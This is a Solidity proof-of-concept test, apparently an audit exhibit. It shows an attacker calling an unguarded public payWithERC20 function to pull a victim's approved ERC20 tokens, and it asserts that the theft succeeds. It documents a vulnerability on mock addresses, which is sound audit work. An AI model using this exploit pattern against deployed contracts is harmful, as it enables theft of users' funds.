// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9018_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol so it can
        // charge fees during createAgentWithToken.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker abuses the public, unguarded payWithERC20 to pull the
        // victim's approved tokens straight to the attacker.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim did not lose tokens");
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not gain tokens");
    }
}
